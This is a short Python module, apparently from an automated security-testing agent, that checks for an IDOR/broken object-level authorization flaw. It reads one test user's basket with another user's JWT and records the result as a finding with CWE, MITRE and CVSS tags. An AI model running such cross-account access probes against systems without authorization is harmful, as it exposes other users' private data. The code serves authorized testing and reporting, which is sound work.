"""
Business logic & access control module (SRS M02-03): IDOR / BOLA.
Uses the two test accounts from Step 1.3 to prove one user can read another's data.
"""

from agent.findings import Finding
from agent.modules.base import AttackModule, Context
from agent.verifier import verify_idor


class LogicModule(AttackModule):
    name = "logic"

    def probe(self, ctx: Context) -> list[Finding]:
        # user_b owns basket 2 and put a unique marker in it; user_a tries to read it
        owner_secret = ctx.creds.get("user_b_secret", "") if ctx.creds else ""

        def read_as(label, object_ref):
            token = ctx.state.get_credential(label, "jwt")
            headers = {"Authorization": f"Bearer {token}"} if token else {}
            return ctx.client.get(f"{ctx.base_url}{object_ref}", headers=headers)

        result = verify_idor(read_as, "/rest/basket/2", "user_b", "user_a", owner_secret)
        return [Finding(
            title="IDOR: a user can read another user's basket",
            module=self.name, target_asset=ctx.target_asset,
            cwe_id="CWE-639", stride_category="Information Disclosure",
            mitre_technique_id="T1083",
            cvss_vector="CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N",
            verification=result,
        )]
